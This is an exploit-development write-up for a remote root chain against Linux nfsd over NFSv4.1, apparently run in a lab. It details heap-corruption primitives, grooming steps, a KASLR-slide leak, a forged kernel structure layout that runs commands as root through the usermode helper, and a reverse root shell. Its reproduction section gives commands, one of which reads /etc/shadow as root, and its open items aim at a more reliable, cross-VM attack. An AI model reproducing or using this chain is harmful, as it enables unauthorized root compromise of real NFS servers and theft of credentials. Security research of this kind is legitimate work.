# TF-2 — remote-only root on `nfsd` (CVE-2026-99362)

Complete write-up of the remote-only endgame: what was built, what was
measured, what is still open.  Everything below refers to
`experiments/tf2_endgame2.py` unless stated otherwise.

TL;DR — a NFSv4.1 client with no local access to the server gets `uid=0`
(root helper in the VM initial namespaces) in ~10 s, with the KASLR slide
voted from the wire; 5/6 runs on 2026-11-28, and one run (i40) launched the
harness as an **unprivileged** uid 1000 to prove the attack path needs no
privilege.  A `shell` payload mode also hands back a reverse **root** shell
(i49), but the trigger currently trips a second bug that freezes the only
vCPU after ~0.1 s, so the interactive session is short-lived until that
cleanup is fixed.

---

## 1. Target and threat model

| Item | Value |
| --- | --- |
| Server | Debian `5.10.0-46-cloud-amd64` (5.10.262-1), `nfsd` |
| Export | `/srv/nfs/shared` (NFSv4.1, TCP 2049) inside an LXC container on the VM |
| Attacker | an NFSv4.1 client; **an unprivileged process**, only TCP/2049 |
| Goal | code execution as root in the server's initial namespaces |

"Remote-only" = every decision (addresses, KASLR slide, which chunk holds
what, when to trigger) is taken from the wire.  `TF_KC=1` exists only as an
*instrument*: it reads `/proc/kcore` + `/proc/kallsyms` to label what
happened, and never feeds a payload or a branch.  Remote runs use `TF_KC=0`
and are labelled `kc:false`, `slide_truth:null`, `text:null` in their JSONL.

## 2. Bug surface and primitives

The NFSv4.1 slot/reply-cache corruption (see the README) gives:

1. **OOB read** of one page past a 42-slot session page: a replayed reply
   echoes the neighbouring page, read over the wire (4096-byte hard cap).
2. **Wire oracle** on any kmalloc-64 chunk `G`: forcing a server-side
   comparison of a slot credential whose `cr_group_info == G` against a
   chosen AUTH_UNIX group list answers *match / no-match* (`10076` vs
   `11002`).  With one group it is a 32-bit equality test on `G+8`.
3. **Controlled free** of a kmalloc-64 chunk: forging a vehicle session's
   slot credential makes `DESTROY_SESSION` `kfree(target)`, in the order the
   slots are forged (descending address, ascending slot index).
4. **Controlled 64-byte allocation**: `EXCHANGE_ID` owner names are
   `kmemdup`-ed verbatim, so a freed chunk can be refilled with arbitrary
   bytes; the same client's `cl_nii_domain` (implementer-id) does the same
   without touching the name trees.

Everything else in the chain is built on those four primitives.

## 3. The endgame, step by step

```
fill kmalloc-96 (512 x 42-slot sessions)
victim: 42 primed AUTH_UNIX creds (14 gids each) -> wire map offset<->chunk
slide  : dedicated groom, vote the KASLR slide from the leaked page+1
trip   : three *adjacent* live group_infos P, P+0x40, P+0x80 (wire-verified)
vehicle: 4 sessions with forged principals (P+0x80 / P+0x40 / P)
gate0  : is P still allocated?          -> oracle, must be "no name there"
conn   : SEQUENCE(AUTH_NULL) on socket X -> nfsd4_conn allocated at P
march  : page-activity proof: a name MUST land in P+0x80 within 256 allocs
free   : one DESTROY frees P+0x80, P+0x40, P (freelist head = P)
names  : EXCHANGE_ID name_A@P, name_S@P+0x40, name_T@P+0x80 (LIFO)
gate   : name_A is at P (oracle), a second name is NOT at P+0x40
trigger: close(X) -> XPT_CLOSE -> svc_delete_xprt -> call_xpt_users
```

The three payload chunks spell a fake `svc_xpt_user` + `subprocess_info`:
`u = P+0x18`, `u->callback = call_usermodehelper_exec_work`, `path` at
`P+0x40`, `argv` at `P+0x48`, `"-c"`/cmd at `P+0xA0`.  `call_xpt_users()`
calls the callback with `u` as the "work" pointer, so the kernel runs
`/<path> -c <cmd>` with uid 0 in the initial namespaces.

### Corrected root causes (do not reintroduce)

1. **The anchor pair must never be forged.**  `vehicle_plan_n` used to pick
   the `anchor`/`anchor_src` slots as forge targets; the vehicle then armed
   them, and the next `SEQUENCE` sent `kfree(P)` through the wrong path
   (`__slab_free`, 120 s RPC timeout).  Fixed by reserving the pair in
   `vehicle_plan_n` + an assertion in `vehicle_forge`, and by
   `disarm_vehicle_strict` before every forge.
2. **T cannot be a `cl_name`.**  The chunk at `P+0x80` was the `cl_name` of
   the "march" client; `EXCHANGE_ID` calls `create_client()` (kmemdup of the
   new name at `P+0x80`) *before* `find_unconfirmed_client_by_name()`, so the
   comparison read the march client (now holding the new name) -> collision
   -> `expire_client()` -> `kfree(P+0x80)`.  `T` is now the implementer
   domain (`nfs_impl_id4.nii_domain`, copied by `xdr_netobj_dup`, in no name
   tree) with a short owner name.
3. **A `group_info` cannot carry a payload**: `svcauth_unix_accept()` calls
   `groups_sort()`, so an ordered payload is destroyed (measured).

## 4. The slide vote (r3x3)

`experiments/tf2_slide.py`: one 4096-byte leak, every qword in the pass-1
text window `[0xffffffff80000000, 0xffffffffc0000000)` is scored against the
embedded `System.map`; accept a slide with **>=3 hits and best >= 3x the
runner-up**.  Measured: 0 wrong accepts on 6167 labelled non-slide windows
(4596 random pages, 371 real slab pages, 1200 synthetic, 4 boots).

The endgame victim (14-gid primes) has a page+1 with no text pointers
(measured i31/i32), so the slide is acquired in a separate phase on dedicated
victims: FILL, 48 warm sessions, a 42-slot session, `CREATE_SESSION` then 48
`BIND_CONN_TO_SESSION` on fresh transports, `prime_null`, mark discovery,
`wire_map`, then the four windows `0xF60 / 0xF00 / 0x6C0 / 0xDE0`.

## 5. Results

### 5.1 Remote-only root, unprivileged attacker

| Run | Result | Notes |
| --- | --- | --- |
| i34 | ROOT | remote slide, 12 hits, 5.9 s |
| i35 | miss | march budget exhausted (lottery) |
| i36 | ROOT | voter fallback (limit: `tf2_slide.py` not on the guest) |
| i37 | ROOT | same |
| i38 | ROOT | same |
| i39 | ROOT | `tf2_slide` after the adapter fix, 31 hits, 0.1 s trigger latency |
| i40 | **ROOT, uid 1000, no sudo** | `loadvm base` + unprivileged harness, 8.8 s |

Proof written by the helper and read by the harness:

```
uid=0(root) gid=0(root) groups=0(root)
Name:   grep
PPid:   832
Uid:    0   0   0   0
Gid:    0   0   0   0
CapEff: 000001ffffffffff
```

The trigger latency (`close(X)` -> proof file) is 0.10-0.11 s.

### 5.2 Shell mode

`TF_PAYLOAD=shell` arms a listener in the harness (an unprivileged process),
writes `/tmp/tf_shell`, then triggers.  The helper writes the proof and
`exec`s `bash -i` back to the listener.  i49 (instrumented slide,
`TF_SLIDE_FORCE=0x3ac00000`) measured:

```
[SH] root shell from 127.0.0.1:46120
bash: no job control in this shell
root@nfs2root-lab:/# ...
[ROOT] proof: uid=0 ... CapEff: 000001ffffffffff
```

The shell is root by construction (the UMH process runs with uid 0, init
namespaces) and the same run's proof confirms it.  Full transcript and the
caveat: `experiments/tf2_i49_shell.evidence.txt`.

The helper script (`experiments/tf2_payload.sh`) also supports a **one-shot
root command**: the unprivileged attacker writes `/tmp/tf_cmd`, the helper
runs it as root and leaves the output in `/srv/nfs/shared/out`.  This is
usable even in the ~0.1 s window.

Measured end-to-end (i58, slide forced, harness as uid 1000):

```
[ROOT] proof at 6.03 s
---OUT---
uid=0(root) gid=0(root) groups=0(root)
CMD_OK
Uid:    0   0   0   0
CapEff: 000001ffffffffff
```

i59 repeats the i49 shell result with host-side artefacts
(`tf2_i59.{log,jsonl}`): shell accepted from `127.0.0.1:41948`, prompt
`root@nfs2root-lab:/#`, same run's proof `uid=0` / `CapEff=000001ffffffffff`.

## 6. What breaks after the trigger

Measured, in order:

1. `kernel BUG at lib/list_debug.c:59` (`__list_del_entry_valid`) in
   `nfsd4_conn_lost+0x40`, called from `svc_delete_xprt` -> `svc_recv` on the
   `nfsd` thread.  The deleted entry's `prev->next` is a payload word
   (`0x0000000200000000`) instead of the entry: a conn linked in a session's
   `se_conns` list had its chunk recycled into the payload.
2. Another variant: `BUG: unable to handle page fault for address
   0000000200000038` in `nfsd4_process_cb_update+0x133` (workqueue
   `nfsd4_callbacks`, `RBX=0x0000000200000000`) — the callback worker walks
   `cl_sessions -> se_conns` and follows our forged `cn_persession.next`.
   `conn_control()` already drains the probe queued by `CREATE_SESSION`
   (`TF_PROBE_DRAIN`, 4 s) on a dedicated clientid; a later walk still occurs.
3. Each oops dies holding a lock (`cl_lock` / `xpt_lock`), so the
   `laundromat_main` worker spins: soft lockups at +20 s, and with
   `VM_CPUS=1` the box is unusable from then on.

That is the "post-trigger cleanup" item.  Until it is fixed the shell is not
interactive; the root command path still is.

## 7. Environment sensitivity (important when reproducing)

The remote slide groom was the fragile part.  The same code and snapshot
measured 5/6 on 2026-11-28 and **0/4 on 2026-11-29** while the shared host sat
at load ~365 (8 cores, our VM has 1 vCPU).  The cause was found on
2026-11-29 (S1, kcore instrumented): the victim's page+1 is a **free,
all-zero buddy page** - the sibling the buddy left when SLUB took the slot
page - and the old groom never allocated it, so there was no text word to
vote on.  Connecting transports *before* `CREATE_SESSION` and keeping unbound
transports open turns page+1 into a live `filp` slab page (`f_op` pointers):
per-victim acceptance 54% -> 84%.  See
`experiments/tf2_stability_findings.md` for the numbers and knobs.

A stale forced slide also produces a very misleading failure: every stage is
`ok` up to `post_gate` and the trigger faults on an NX page.  The forced slide
must match the snapshot (2026-11-29: inst-1 `0x400000`, inst-3 `0x25000000`,
inst-4 `0x22200000`); `TF_SLIDE_FORCE=truth` with `TF_KC=1` prints the truth.

## 8. Reproduce

Lab: `./lab/multi.sh up 1` (inst-1, `VM_CPUS=1`), SSH `lab@127.0.0.1:2223`,
key `lab/vm/id_lab`, nfsd container `10.0.3.50:2049`, export
`/srv/nfs/shared`.

```sh
# fast snapshot cycles instead of a 40 s boot (host reconciler kills qemu)
experiments/tf2_vmctl.sh snap base
experiments/tf2_vmctl.sh restore base

# one run, unprivileged attack path, artefacts pulled at once
experiments/tf2_drive.sh i70 endgame

# shell mode (listener inside the harness; /tmp/tf_shell tells the helper)
experiments/tf2_drive.sh i71 endgame TF_PAYLOAD=shell TF_SHELL_TIMEOUT=20

# one-shot root command
experiments/tf2_drive.sh i72 endgame TF_CMD_SH='id; cat /etc/shadow | head -3'

# instrumented (kcore) run with a known slide, for debugging
experiments/tf2_drive.sh i73 endgame TF_KC=1 TF_SLIDE_FORCE=0x3ac00000
```

Main knobs (`tf2_endgame2.py`): `TF_PAYLOAD=id|shell`, `TF_SHELL_HOST/PORT/
TIMEOUT/INTERACTIVE`, `TF_SHELL_CFG`, `TF_SLIDE_FORCE`, `TF_VICTIMS`,
`TF_WARM`, `TF_NCONN`, `TF_MARCH_BUDGET`, `TF_PROBE_DRAIN`, `TF_KC=1`,
`TF_CMD` (payload path), `TF_PROOF`.

## 9. Evidence index

| File | What |
| --- | --- |
| `tf2_i{34,36,37,38,39}.{log,jsonl}` | remote-only ROOT runs (i35 = march miss) |
| `tf2_i40.{log,jsonl}`, `tf2_dmesg_i40.txt` | ROOT as uid 1000, no sudo |
| `tf2_i49_shell.evidence.txt` | reverse root shell transcript |
| `tf2_i{51,53,55}.{log,jsonl}` | 2026-11-29 forced-slide runs (trigger/wedge data) |
| `tf2_xv{1,2}.jsonl` | cross-VM attempts (not solved) |
| `tf2_endgame_findings.md` | chronological engineering log (sections 0-9.9) |
| `tf2_chain_findings.md`, `tf2_slide_findings.md`, `tf2_page1_findings.md` | per-phase measurements |
| `tf2_payload.sh`, `tf2_drive.sh`, `tf2_vmctl.sh` | payload, driver, snapshot helper |

## 10. Open items

1. Post-trigger cleanup: keep the recycled conn out of `se_conns` / make
   `call_xpt_users` see a consistent `xpt_users` list (the transport is
   closed by our own trigger), so the box survives and the shell is usable.
2. Cross-VM attacker (`xv2`): right slide, then an RPC timeout and a
   `laundromat_main` spin on the target.
3. Slide-groom stability under host load (see section 7).
